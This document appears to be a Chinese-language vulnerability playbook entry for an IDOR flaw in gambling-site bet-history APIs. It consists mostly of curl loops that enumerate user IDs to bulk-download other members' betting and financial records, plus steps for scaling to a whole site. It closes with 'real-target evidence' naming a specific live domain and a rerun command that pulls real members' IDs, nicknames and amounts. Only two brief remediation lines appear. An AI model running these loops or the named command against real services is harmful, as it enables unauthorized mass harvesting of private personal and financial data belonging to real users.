---
title: 注单 / 流水接口越权批量拉取（全站会员数据）
cve: 无（业务逻辑）
severity: high
cvss: 8.6
product: 自研注单与报表接口（博彩）
versions: 任意
ports: 80, 443
keywords: 注单, 流水, idor, 越权, 批量, 报表
entry: /api/bet/list?uid=  /api/report/bet
verified: true
sources: 公开资料整理（业务逻辑类，无 CVE）
---

## 指纹


```
GET /api/bet/list?uid=1001&page=1&size=20
GET /api/report/bet?startDate=..&endDate=..
GET /api/order/history?memberId=
```

## 前置条件


- 普通会员 token；接口带 uid/memberId 参数。

## PoC


```bash
# 1) 自己的注单（基线）
curl -s 'https://target/api/bet/list?uid=<自己>&page=1&size=20' -H "Authorization: Bearer <t>" | head -c 300

# 2) 换 uid 遍历他人
for u in 1001 1002 1003; do
  echo "== $u"
  curl -s "https://target/api/bet/list?uid=$u&page=1&size=20" -H "Authorization: Bearer <t>" | head -c 200
done
# 判定：返回他人注单（含 betAmount/win/lose）= 命中

# 3) 批量（限速，别打崩）
for u in $(seq 1001 1100); do curl -s "https://target/api/bet/list?uid=$u&size=100" -H "Authorization: Bearer <t>" >> /tmp/bets.jsonl; done
wc -l /tmp/bets.jsonl
```

## 利用步骤


1. 先做 2（单用户对比），确认无行级鉴权；
2. 再小批量（100 个 uid）证明规模，按判据全站拉；
3. 数据能反推会员资金与代理结构——作为影响面证据；
4. 证据：他人 uid 的注单响应（打码手机号/卡号）。

## 修复与缓解


- 接口按 token 里的 uid 过滤，忽略请求里的 uid；代理只看自己下级。
- 加访问频次限制与审计。

## 参考


- OWASP API Security Top 10 API1 BOLA。

## 判据检查表（从正文抽取）


| 可观测点 | 说明 |
|---|---|
| echo "== $u" | 见正文对应段落 |
| curl -s "https://target/api/bet/list?uid=$u&page=1&size=20" -H "Authorization: | 见正文对应段落 |
| 4. 证据：他人 uid 的注单响应（打码手机号/卡号）。 | 见正文对应段落 |

## 证据与定级（通用口径）


| 证据 | 等级 | 说法 |
|---|---|---|
| 仅版本/指纹不符 | L2 | 疑似，不入结论 |
| 单条判据可复现（一次请求/命令） | L3 | 存在缺陷 |
| 取到他人数据或资金状态变化（1–2 条样例） | L4 | 可举证 |
| 取得可重复业务效果（到账/发货/登录/出款） | L5 | 可利用 |

## 实测证据（真实目标，2026-11-17）
- 目标：bethaus.com (platformv2, brand 12) ｜ 等级：L4 ｜ 时间：2026-11-17 13:22-13:42 +08
- 原始响应：（内部报告 #F6，路径已隐去）
- 复跑命令：
```bash
curl -s 'https://platformv2.bethaus.com/api/v1/feed/bets' -H 'Origin: https://bethaus.com'
```
- 响应要点：`未授权实时注单流 + 中奖播报，含真实会员 user_id / 昵称 / 金额，可直接作为 IDOR 的 uid 来源`
